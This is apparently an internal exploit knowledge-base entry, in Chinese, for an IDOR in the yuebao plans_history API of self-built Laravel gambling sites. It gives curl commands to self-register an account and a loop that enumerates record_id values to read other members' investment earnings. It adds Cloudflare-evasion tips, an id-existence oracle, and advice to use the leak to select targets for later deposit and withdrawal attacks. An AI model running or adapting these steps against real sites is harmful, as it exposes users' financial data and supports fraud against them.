# 自研 Laravel 博彩站群 /api/yuebao/plans_history?record_id= 持仓收益明细 IDOR

## 归属类型
水平访问控制验证（IDOR，读接口）。持仓收益明细接口只按客户端传入的自增 `record_id` 查询，**不校验该持仓记录是否属于当前 JWT 主体**。任何登录会员（含零余额、零持仓的新号）都能读到他人理财（余额宝）持仓的每期收益明细。

## 前置条件
1. 目标为自研 Laravel/Sanctum 风格博彩站群：`/api/member/register` 自注册发 JWT、`/api/yuebao/plans` 我的持仓、`/api/yuebao/plans_history` 持仓收益明细。
2. 任意合法 JWT（该站注册不校验图形验证码，匿名 `POST /api/member/register` 即可拿到）。
3. Cloudflare 前置时用 `curl --noproxy '*'` 直连，固定浏览器 UA。请求头带 `Origin: https://<站点>`。

## 复现步骤
### 0) 拿登录态
 UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
 JWT=$(curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
 -X POST 'https://TARGET/api/member/register' \
 -d '{"username":"u<rand>","password":"Aa123456","password_confirmation":"Aa123456"}' \
 | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["token"])')

### 1) 建立"自己无持仓"基线
 curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $JWT" \
 'https://TARGET/api/yuebao/plans'
 # 新号应为 total=0 / 空列表 —— 自己名下没有任何持仓记录

### 2) 用任意 record_id 读他人持仓收益明细（IDOR 探测）
 for rid in 1 2 3 4 5 6; do
 echo -n "record_id=$rid -> "
 curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $JWT" \
 -H "Origin: https://TARGET" \
 "https://TARGET/api/yuebao/plans_history?record_id=$rid"; echo
 done

## 判据（如何确认成立）
- 自己 `/api/yuebao/plans` 为 total=0（无任何持仓）时，`record_id=1`、`3` 等仍返回 **200 `{"status":"success","code":200,"data":[{"id":..,"member_plan_id":1,"interest":"0.90","times":4,"calc_at":".."},...]}`** —— 返回的 `member_plan_id` 与自己无持仓矛盾 ⇒ 读到他人持仓的收益明细，未做 ownership 校验。
- 遍历不同 `record_id` 得到不同 `member_plan_id` 的明细 ⇒ 可批量拖取全站持仓收益。
- 不存在的 record（如 `record_id>=6`）返回 **422「record id 不存在」** —— 存在性 oracle，界定有效 id 段（本例有效为 1-4）。
- 关键对照：**本账号 plans total=0 却读到 member_plan_id=1/3 的收益** = 归属校验缺失的铁证（不只是"参数被忽略"，因为返回数据随 record_id 变化且为他人主体）。

## 影响与局限
- 已证实：读接口 IDOR，泄露他人理财持仓的每期收益金额（interest）、期数（times）、结算时间（calc_at）。
- 局限：单条仅泄露收益明细，不含可直接变现的凭据；需遍历自增 id 才能成批拖取，故定级 medium。可作为"哪些会员有余额/在理财"的画像与后续资金链（充值/提现）目标筛选依据。

## 失败/常见原因
- 401 / 未按预期返回 200：JWT 失效或漏带 `Authorization: Bearer`。
- 422「record id 不存在」：该 record_id 不在有效段内（先小范围试 1..N 定位有效 id）。
- 返回空 data 而非他人数据：该 record 的会员确实无收益结算记录，换 id 或稍后重试。
- 403 / Cloudflare challenge：改 `--noproxy '*'` 直连 + 固定浏览器 UA，必要时降频。
- 与同站 `/api/drawing` 的 `member_bank_id` 归属缺失（kb 772）是**不同利用点**：本条是读收益明细（record_id），772 是提现写接口引用他人银行卡（bank_id），不要混淆。

## 注意
本条名称标题为 plans_history IDOR，但原始 finding 摘要/证据里混入了 /api/drawing 的 member_bank_id 验证内容；那部分与已入库 kb 772 重复，本条只记 plans_history 这一独立利用点。
